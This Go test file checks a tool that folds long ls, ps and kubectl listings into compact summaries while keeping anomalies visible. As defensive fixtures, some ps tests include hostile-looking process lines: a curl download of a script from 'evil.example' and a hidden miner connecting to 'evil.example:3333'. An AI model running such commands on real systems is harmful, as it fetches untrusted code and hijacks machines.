package compact

import (
	"fmt"
	"strings"
	"testing"
)

// Deterministic mixed fixtures: interleaved name families plus injected anomalies.

func mixedLs(n int) (text string, anomalies []string) {
	var b strings.Builder
	b.WriteString("total 4242\n")
	b.WriteString("drwxr-xr-x  5 dev dev 4096 Mar  3 10:00 .\ndrwxr-xr-x 20 dev dev 4096 Mar  3 10:00 ..\n")
	for i := 0; i < n; i++ {
		switch i % 4 {
		case 0:
			fmt.Fprintf(&b, "-rw-r--r-- 1 dev dev %6d Mar %2d 10:%02d report_%03d_final.csv\n", 1000+i*13%9000, 1+i%28, i%60, i)
		case 1:
			fmt.Fprintf(&b, "-rw-r--r-- 1 dev dev %6d Mar %2d 11:%02d img_%04d.png\n", 2000+i*17%9000, 1+i%28, i%60, i)
		case 2:
			fmt.Fprintf(&b, "-rw-r--r-- 1 dev dev %6d Mar %2d 12:%02d data-%08x.json\n", 300+i*7%900, 1+i%28, i%60, 0xdeadbe00+i*977)
		default:
			fmt.Fprintf(&b, "-rw-r--r-- 1 dev dev %6d Mar %2d 13:%02d obj_mod%d.o\n", 500+i%700, 1+i%28, i%60, i)
		}
	}
	for _, a := range []string{
		"-rwsr-xr-x 1 root root  54256 Mar  3 10:00 sudo-helper",
		"-rwxrwsr-x 1 dev dev   9000 Mar  3 10:00 setgid-tool",
		"-rw-rw-rw- 1 dev dev    120 Mar  3 10:00 world-writable.conf",
		"-rw-r--r-- 1 dev dev 48000000 Mar  3 10:00 huge-dump.sql",
		"lrwxrwxrwx 1 dev dev     11 Mar  3 10:00 current -> releases/v2",
		"drwxr-xr-x 2 root root 4096 Mar  3 10:00 rootdir",
	} {
		b.WriteString(a + "\n")
		anomalies = append(anomalies, a)
	}
	return b.String(), anomalies
}

func mixedPS(n int) (text string, anomalies, pids []string) {
	var b strings.Builder
	b.WriteString("USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n")
	row := func(user string, pid int, cpu, mem float64, stat, cmd string) string {
		return fmt.Sprintf("%-8s %7d %4.1f %4.1f 123456 %5d ?        %-4s 10:00   0:01 %s", user, pid, cpu, mem, 20000+pid%999, stat, cmd)
	}
	for i := 0; i < n; i++ {
		var l string
		pid := 100 + i*7
		switch i % 5 {
		case 0:
			l = row("app", pid, 0.1, 0.4, "Ss", fmt.Sprintf("python worker.py --id %d --queue default", i))
		case 1:
			l = row("www", pid, 0.0, 0.2, "S", "nginx: worker process")
		case 2:
			l = row("root", pid, 0.0, 0.0, "I<", fmt.Sprintf("[kworker/%d:1-events]", i%8))
		case 3:
			l = row("app", pid, 0.3, 1.1, "Sl", "node server.js")
		default:
			l = row("pg", pid, 0.2, 2.0, "Ss", "postgres: writer process")
		}
		pids = append(pids, fmt.Sprint(pid))
		b.WriteString(l + "\n")
	}
	for i, a := range []string{
		row("app", 9001, 0.0, 0.0, "Z", "[sh] <defunct>"),
		row("app", 9002, 0.0, 0.0, "Z", "[tool] <defunct>"),
		row("app", 9003, 98.7, 3.0, "R", "stress --cpu 8 "+strings.Repeat("x", 450)),
		row("pg", 9004, 4.0, 41.0, "D", "postgres: checkpointer"),
		row("dev", 9005, 0.0, 0.1, "T", "vim notes.txt"),
	} {
		b.WriteString(a + "\n")
		anomalies = append(anomalies, a)
		pids = append(pids, fmt.Sprint(9001+i))
	}
	return b.String(), anomalies, pids
}

func mixedKC(n int) (text string, anomalies []string) {
	var b strings.Builder
	b.WriteString("NAMESPACE   NAME                          READY   STATUS    RESTARTS   AGE\n")
	for i := 0; i < n; i++ {
		ns, dep := []string{"prod", "staging", "kube-system"}[i%3], []string{"api", "web", "worker", "cache"}[i%4]
		fmt.Fprintf(&b, "%-11s %s-%010x-%c%c%c%c%c   1/1     Running   0          %dd\n", ns, dep, 0x5b8c4d3a21+i*7919, 'a'+i%26, 'b'+i%20, 'k'+i%9, 'x'+i%3, '0'+i%10, 1+i%30)
	}
	for _, a := range []string{
		"prod        api-5b8c4d3a21-aaaaa   0/1     CrashLoopBackOff   47 (3m ago)   2d",
		"prod        api-5b8c4d3a22-bbbbb   0/1     Pending            0             5m",
		"prod        web-5b8c4d3a23-ccccc   0/1     ImagePullBackOff   0             1h",
		"prod        web-5b8c4d3a24-ddddd   0/1     Error              0             1h",
		"prod        worker-5b8c4d3a25-eeeee   0/1     OOMKilled          3 (1h ago)    1d",
		"prod        worker-5b8c4d3a26-fffff   1/1     Terminating        0             9d",
		"staging     cache-5b8c4d3a27-ggggg   1/1     Running            9 (2h ago)    4d",
		"staging     cache-5b8c4d3a28-hhhhh   1/2     Running            0             4d",
	} {
		b.WriteString(a + "\n")
		anomalies = append(anomalies, a)
	}
	b.WriteString("prod        migrate-20260303-x7k2p   0/1     Completed          0             3h\n")
	b.WriteString("prod        migrate-20260303-y8m3q   0/1     Completed          0             3h\n")
	return b.String(), anomalies
}

func TestListingLs(t *testing.T) {
	for _, n := range []int{100, 300, 500} {
		text, anoms := mixedLs(n)
		view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
		if !ok {
			t.Fatalf("ls %d: not folded", n)
		}
		checkLines(t, view, anoms)
		r := float64(len(view)) / float64(len(text))
		t.Logf("RATIO ls %d: %d -> %d  %.3f (generic fold before: %.3f)", n, len(text), len(view), r, float64(len(foldAuto2(text)))/float64(len(text)))
		if r > 0.25 {
			t.Errorf("ls %d: ratio %.3f", n, r)
		}
		if !strings.Contains(view, "report_{000..") || !strings.Contains(view, "data-<hex>.json x") {
			t.Errorf("ls %d: pattern/hash summary missing:\n%s", n, view)
		}
		if strings.Contains(view, "data-deadbe") {
			t.Errorf("ls %d: hash names should be counted, not listed", n)
		}
		if Compact("auto", text, fuzzID, "") != view {
			t.Errorf("ls %d: auto does not route to listing fold", n)
		}
		checkRecoverable(t, "ls", "auto", text, view)
	}
}

func TestListingPS(t *testing.T) {
	for _, n := range []int{100, 250, 500} {
		text, anoms, pids := mixedPS(n)
		view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
		if !ok {
			t.Fatalf("ps %d: not folded", n)
		}
		checkLines(t, view, anoms[:2])
		checkLines(t, view, anoms[3:])
		if !strings.Contains(view, " [...]") || strings.Contains(view, strings.Repeat("x", 401)) {
			t.Errorf("ps %d: long anomaly row not capped", n)
		}
		for _, p := range pids {
			if !strings.Contains(view, p) {
				t.Fatalf("ps %d: PID %s missing", n, p)
			}
		}
		r := float64(len(view)) / float64(len(text))
		t.Logf("RATIO ps %d: %d -> %d  %.3f (generic fold before: %.3f)", n, len(text), len(view), r, float64(len(foldAuto2(text)))/float64(len(text)))
		if r > 0.3 {
			t.Errorf("ps %d: ratio %.3f", n, r)
		}
		checkRecoverable(t, "ps", "auto", text, view)
	}
}

func TestListingKubectl(t *testing.T) {
	for _, n := range []int{100, 300, 500} {
		text, anoms := mixedKC(n)
		view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
		if !ok {
			t.Fatalf("kc %d: not folded", n)
		}
		checkLines(t, view, anoms)
		r := float64(len(view)) / float64(len(text))
		t.Logf("RATIO kc %d: %d -> %d  %.3f (generic fold before: %.3f)", n, len(text), len(view), r, float64(len(foldAuto2(text)))/float64(len(text)))
		if r > 0.2 {
			t.Errorf("kc %d: ratio %.3f", n, r)
		}
		// F1: Completed pods are their own class, never in a Running summary.
		if !strings.Contains(view, "Completed 0/1 (2): pods restarts=0") || strings.Contains(view, "migrate-20260303 Running") {
			t.Errorf("kc %d: Completed mishandled:\n%s", n, view)
		}
		for _, l := range strings.Split(view, "\n") {
			if strings.HasPrefix(l, "# ") && strings.Contains(l, "Running") && strings.Contains(l, "Completed") {
				t.Errorf("kc %d: Completed mixed with Running: %s", n, l)
			}
		}
		checkRecoverable(t, "kc", "auto", text, view)
	}
}

func TestListingKubectlHeuristicFallbackNeverGrows(t *testing.T) {
	// Names without RS-hash shape: every pod its own class would explode; must not grow.
	var b strings.Builder
	b.WriteString("NAME        READY   STATUS    RESTARTS   AGE\n")
	for i := 0; i < 200; i++ {
		fmt.Fprintf(&b, "pod-name-%c%c%c%c-longer-unique-%d   1/1     Running   0          1d\n", 'a'+i%26, 'a'+i/26%26, 'a'+i/7%26, 'a'+i/3%26, i)
	}
	view, ok := foldListing(b.String(), fuzzID, defaultRecoverCmd)
	if ok && len(view) >= b.Len() {
		t.Fatalf("view grew: %d >= %d", len(view), b.Len())
	}
	if ok && strings.Count(view, "\n# ") > 10 {
		t.Fatalf("class explosion:\n%s", view)
	}
}

func TestListingFallsBack(t *testing.T) {
	ls, _ := mixedLs(100)
	ps, _, _ := mixedPS(100)
	kc, _ := mixedKC(100)
	lsh := strings.Replace(ls, " 1000 Mar", "  4.0K Mar", 1)
	cases := map[string]string{
		"ls -lh":              lsh,
		"ls blank line":       strings.Replace(ls, "img_0001.png\n", "img_0001.png\n\n", 1),
		"ls junk row":         ls + "not a listing row\n",
		"ls long-iso":         strings.ReplaceAll(ls, "Mar  3 10:00", "2026-03-03 10:00"),
		"ls CRLF":             strings.ReplaceAll(ls, "\n", "\r\n"),
		"ls too few rows":     "total 4\n-rw-r--r-- 1 a a 1 Jan  1 00:00 x\n-rw-r--r-- 1 a a 1 Jan  1 00:00 y\n",
		"ps -ef":              "UID        PID  PPID  C STIME TTY          TIME CMD\n" + strings.Repeat("root         1     0  0 10:00 ?        00:00:01 /sbin/init\n", 100),
		"ps -o wide":          strings.Replace(ps, "COMMAND", "COMMAND  EXTRA", 1),
		"ps short row":        ps + "app 1 0.0\n",
		"ps bad pid":          ps + "app      x  0.0  0.0 1 1 ? S 10:00 0:00 cmd\n",
		"kubectl -o wide":     strings.Replace(kc, "AGE", "AGE   IP   NODE", 1),
		"kubectl bad ready":   kc + "prod x-1-abcde  one   Running 0 1d\n",
		"kubectl short row":   kc + "prod x-1-abcde 1/1\n",
		"kubectl bad restart": strings.Replace(kc, "   0          1d", "   many       1d", 1),
		"docker ps":           "CONTAINER ID   IMAGE   COMMAND   CREATED   STATUS   PORTS   NAMES\n" + strings.Repeat("abc123def456   nginx   \"nginx -g\"   2 days ago   Up 2 days   80/tcp   web\n", 100),
		"markdown":            "| a | b |\n|---|---|\n" + strings.Repeat("| 1 | 2 |\n", 100),
		"braces in ls":        strings.Replace(ls, "img_0001.png", "img_{0001}.png", 1),
		"empty":               "",
	}
	for name, text := range cases {
		if view, ok := foldListing(text, fuzzID, defaultRecoverCmd); ok {
			t.Errorf("%s: should fall back, got view:\n%.300s", name, view)
		}
	}
	// near-miss still goes through the generic path unchanged
	if got, want := Compact("auto", lsh, fuzzID, ""), foldAuto2(lsh); got != want {
		t.Errorf("fallback differs from generic path")
	}
}

// foldAuto2 is foldAuto minus the listing step.
func foldAuto2(original string) string {
	if cand := foldWithRecover(original, fuzzID, defaultRecoverCmd); compactEnough(original, cand) {
		return cand
	}
	if cand := foldDiagnostics(original, fuzzID, defaultRecoverCmd); compactEnough(original, cand) {
		return cand
	}
	if cand := foldSearch(original, fuzzID, defaultRecoverCmd); compactEnough(original, cand) {
		return cand
	}
	if cand := foldGeneric(original, fuzzID, defaultRecoverCmd); compactEnough(original, cand) {
		return cand
	}
	return original
}

// Guard for hooks_bench's non-listing formats: no other corpus triggers the detectors.
func TestListingDoesNotTriggerOnOtherFormats(t *testing.T) {
	for _, f := range fixtures() {
		if strings.HasPrefix(f.name, "ls-la") || strings.HasPrefix(f.name, "ps-aux") || strings.HasPrefix(f.name, "kubectl") {
			continue
		}
		if view, ok := foldListing(f.text, fuzzID, defaultRecoverCmd); ok {
			t.Errorf("%s triggered listing fold:\n%.200s", f.name, view)
		}
	}
	for i, s := range fuzzSeeds()[:17] { // seeds before fxLsLa/fxPS/fxPods
		if _, ok := foldListing(s, fuzzID, defaultRecoverCmd); ok {
			t.Errorf("seed %d triggered listing fold: %.100q", i, s)
		}
	}
}

func checkLines(t *testing.T, view string, want []string) {
	t.Helper()
	have := map[string]bool{}
	for _, l := range strings.Split(view, "\n") {
		have[l] = true
	}
	for _, w := range want {
		if len(w) > listingRowCap {
			w = capRow(w)
		}
		if !have[w] {
			t.Errorf("anomaly row missing: %.120q", w)
		}
	}
}

func TestCompressNamesRoundTrip(t *testing.T) {
	var names []string
	for i := 0; i < 300; i += 4 {
		names = append(names, fmt.Sprintf("a_%03d.x", i))
	}
	for i := 10; i < 40; i++ {
		names = append(names, fmt.Sprintf("b%d", i))
	}
	names = append(names, "b99", "plain", "c_1.o", "c_7.o")
	got := compressNames(names)
	for _, want := range []string{"a_{000..296/4}.x", "b{10..39,99}", "plain", "c_1.o", "c_7.o"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in %q", want, got)
		}
	}
}

const psHdr = "USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n"

func psRowF(user string, pid int, cpu, mem float64, stat, cmd string) string {
	return fmt.Sprintf("%-8s %7d %4.1f %4.1f 123456 %5d ?        %-4s 10:00   0:01 %s", user, pid, cpu, mem, 20000+pid%999, stat, cmd)
}

func psBulk(n int, cmd string) string {
	var b strings.Builder
	b.WriteString(psHdr)
	for i := 0; i < n; i++ {
		b.WriteString(psRowF("app", 100+i, 0.1, 0.4, "Ss", cmd) + "\n")
	}
	return b.String()
}

func TestListingPSDifferingCommandStaysVisible(t *testing.T) {
	good := "/usr/bin/python3 /opt/app/very/long/path/service_good.py --x 1"
	evil := "/usr/bin/python3 /opt/app/very/long/path/service_evil.py --x 1"
	text := psBulk(200, good) + psRowF("app", 999, 0.1, 0.4, "Ss", evil) + "\n"
	view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
	if !ok {
		t.Fatal("not folded")
	}
	if !strings.Contains(view, "999 "+evil) {
		t.Errorf("differing command hidden:\n%s", view)
	}
	for _, l := range strings.Split(view, "\n") {
		if strings.Contains(l, "service_good") && strings.Contains(l+" ", " 999 ") {
			t.Errorf("PID 999 folded into the good group:\n%s", view)
		}
	}
}

func TestListingPSKeepsArgs(t *testing.T) {
	cmd := "sh -c curl http://evil.example/x.sh --output /tmp/x"
	text := psBulk(60, "node server.js") + psRowF("app", 998, 0.1, 0.4, "Ss", cmd) + "\n"
	view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
	if !ok || !strings.Contains(view, cmd) {
		t.Errorf("args stripped (ok=%v):\n%s", ok, view)
	}
}

func TestListingPSIsolatedPredicates(t *testing.T) {
	long := "/usr/bin/tool " + strings.Repeat("a", 90) + " end"
	for name, row := range map[string]string{
		"cpu":     psRowF("app", 990, 25.0, 0.1, "S", "tiny"),
		"mem":     psRowF("app", 991, 0.0, 6.0, "S", "tiny"),
		"longcmd": psRowF("app", 992, 0.0, 0.1, "S", long),
	} {
		text := psBulk(60, "node server.js") + row + "\n"
		view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
		if !ok || !strings.Contains(view, row+"\n") {
			t.Errorf("%s: row not kept verbatim (ok=%v):\n%s", name, ok, view)
		}
	}
}

// Every other row shares the modal perms and owner, so the named predicate is
// the only one that can flag the odd row (directories skip the perm-mismatch rule).
func TestListingLsIsolatedPredicates(t *testing.T) {
	var b strings.Builder
	b.WriteString("total 1\n")
	for i := 0; i < 20; i++ {
		fmt.Fprintf(&b, "-rw-r--r-- 1 dev dev %6d Mar  3 10:%02d file_%02d.txt\n", 100+i, i, i)
	}
	base := b.String()
	for name, row := range map[string]string{
		"setuid":         "drwsr-xr-x 2 dev dev 4096 Mar  3 10:00 sdir",
		"sticky":         "drwxr-xr-t 2 dev dev 4096 Mar  3 10:00 tdir",
		"world-writable": "drwxr-xrwx 2 dev dev 4096 Mar  3 10:00 wdir",
	} {
		view, ok := foldListing(base+row+"\n", fuzzID, defaultRecoverCmd)
		if !ok || !strings.Contains(view, row+"\n") {
			t.Errorf("%s: row not kept verbatim (ok=%v):\n%s", name, ok, view)
		}
	}
}

func psView(t *testing.T, text string) string {
	t.Helper()
	view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
	if !ok {
		t.Fatalf("not folded")
	}
	return view
}

func TestListingPSArgsAfterDoubleDashVisible(t *testing.T) {
	good := "/usr/bin/agent --serve --config /etc/agent.yml"
	evil := good + " --evil http://evil.example/x"
	text := psBulk(200, good) + psRowF("app", 999, 0.1, 0.4, "Ss", evil) + "\n"
	if view := psView(t, text); !strings.Contains(view, "--evil http://evil.example/x") {
		t.Errorf("args after -- hidden:\n%s", view)
	}
}

func TestListingPSUserDifferenceVisible(t *testing.T) {
	cmd := "/usr/sbin/cron -f"
	var b strings.Builder
	b.WriteString(psHdr)
	for i := 0; i < 150; i++ {
		b.WriteString(psRowF("root", 100+i, 0.1, 0.4, "Ss", cmd) + "\n")
	}
	for i := 0; i < 5; i++ { // >3 rows so the user shows in a bulk key, not a small row
		b.WriteString(psRowF("mallory", 900+i, 0.1, 0.4, "Ss", cmd) + "\n")
	}
	view := psView(t, b.String())
	if !strings.Contains(view, "# mallory "+cmd+" (5)") || !strings.Contains(view, "# root "+cmd+" (150)") {
		t.Errorf("user not separated:\n%s", view)
	}
}

func TestListingPSDigitOnlyDifferenceVisible(t *testing.T) {
	var b strings.Builder
	b.WriteString(psHdr)
	pid := 100
	for _, port := range []string{"8080", "9090"} {
		for i := 0; i < 100; i++ {
			b.WriteString(psRowF("app", pid, 0.1, 0.4, "Ss", "/usr/bin/srv --port "+port) + "\n")
			pid++
		}
	}
	b.WriteString(psRowF("app", 5000, 0.1, 0.4, "Ss", "/usr/bin/srv --port 4444") + "\n")
	view := psView(t, b.String())
	for _, p := range []string{"8080", "9090", "4444"} {
		if !strings.Contains(view, "--port "+p) {
			t.Errorf("--port %s not visible:\n%s", p, view)
		}
	}
}

func TestListingPSFragmentedKeepsCommands(t *testing.T) {
	var b strings.Builder
	b.WriteString(psHdr)
	pid := 100
	for f := 0; f < 60; f++ {
		for i := 0; i < 4; i++ {
			b.WriteString(psRowF("app", pid, 0.1, 0.4, "Ss", fmt.Sprintf("/opt/svc%d/run --id %d", f, f)) + "\n")
			pid++
		}
	}
	for i := 0; i < 4; i++ {
		b.WriteString(psRowF("app", pid, 0.1, 0.4, "Ss", "/tmp/.x/miner --pool evil.example:3333") + "\n")
		pid++
	}
	text := b.String()
	view, ok := foldListing(text, fuzzID, defaultRecoverCmd)
	if !ok {
		if got := Compact("auto", text, fuzzID, defaultRecoverCmd); got != foldAuto2(text) {
			t.Errorf("fallback differs from generic fold")
		}
		return
	}
	if !strings.Contains(view, "/tmp/.x/miner --pool evil.example:3333") {
		t.Errorf("miner hidden:\n%s", view)
	}
	for f := 0; f < 60; f++ {
		if !strings.Contains(view, fmt.Sprintf("/opt/svc%d/run --id %d", f, f)) {
			t.Fatalf("family %d command hidden", f)
		}
	}
}

// Non-anomalous ps commands are <= listingCmdLong, so the 400 B cap on verbatim
// small-class rows is a backstop; assert it directly on the row shape used there.
func TestListingPSSmallRowCap(t *testing.T) {
	row := capRow("1234 " + strings.Repeat("b", 600))
	if len(row) > listingRowCap+len(" [...]") || !strings.HasSuffix(row, " [...]") || strings.Contains(row, strings.Repeat("b", listingRowCap)) {
		t.Errorf("capRow: %d bytes", len(row))
	}
}
